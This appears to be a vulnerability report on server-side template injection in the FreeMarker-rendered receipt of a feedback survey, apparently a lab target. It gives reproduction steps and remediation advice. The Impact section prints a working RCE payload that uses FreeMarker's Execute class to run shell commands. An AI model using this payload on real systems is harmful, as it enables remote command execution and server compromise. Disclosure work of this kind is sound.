## Title
PulseFeedback - Customer Onboarding & Survey Receipt SSTI (FreeMarker)

## Description
**Affected URL:** https://freemarker.pwnedbox.site/
The PulseFeedback customer onboarding survey passes user-supplied
form field values (Name, Company, feedback text) directly into a
FreeMarker template when rendering the confirmation receipt. The
server interpolates these values as FreeMarker expressions rather
than treating them as plain string data.

FreeMarker uses the ${...} syntax for expression evaluation. By
injecting ${7*7} into the Name, Company, and feedback fields,
the value 49 is returned in the rendered receipt, confirming full
SSTI. All three user-supplied text fields are vulnerable.

## Steps to Reproduce
1. Navigate to https://freemarker.pwnedbox.site/ — PulseFeedback
   Onboarding Check-in survey.
2. Fill in the form with the following values:
   - Your Name:    Jordan Hayes${7*7}
   - Work Email:   jhayes@northbridgefreight.com
   - Company:      Northbridge Freight${7*7}
   - Plan:         Team Workspace
   - NPS Rating:   10
   - Feedback:     CSV import and role permissions worked
                   out of the box for our team.${7*7}
3. Click "Submit Feedback".
4. The confirmation receipt renders the following:
   - Submitted By: Jordan Hayes49
   - Company:      Northbridge Freight49
   - Feedback:     CSV import and role permissions worked
                   out of the box for our team.49
5. ${7*7} evaluated to 49 in all three fields — FreeMarker
   executed the expression server-side.


## POC (Proof of Concept)
<img width="1920" height="977" alt="1" src="https://github.com/user-attachments/assets/87eb6d64-a6a0-4378-b842-a638fa6c5540" />
<img width="1918" height="975" alt="2" src="https://github.com/user-attachments/assets/fa1b2009-e80c-4c1b-9530-b1749e25d910" />


## Impact
An attacker can inject arbitrary FreeMarker expressions into the
survey Name, Company, and feedback text fields. The expressions are
evaluated server-side during receipt rendering. FreeMarker's
Execute class allows escalation to full RCE via:
${"freemarker.template.utility.Execute"?new()("id")}
enabling complete server compromise — arbitrary command execution,
file read, and lateral movement.


## Remediation
1. Never interpolate raw user input into FreeMarker template source
   — pass values as data model variables only
   (e.g. template.process(dataModel, out) where dataModel contains
   pre-assigned safe strings, never template expressions).
2. Escape user-supplied values before passing them to the template
   engine — strip or encode ${ and #{ delimiters at input.
3. Run FreeMarker with a restricted TemplateClassResolver
   (e.g. TemplateClassResolver.SAFER_RESOLVER or ALLOWS_NOTHING)
   to block access to Execute and other dangerous classes even if
   injection occurs.
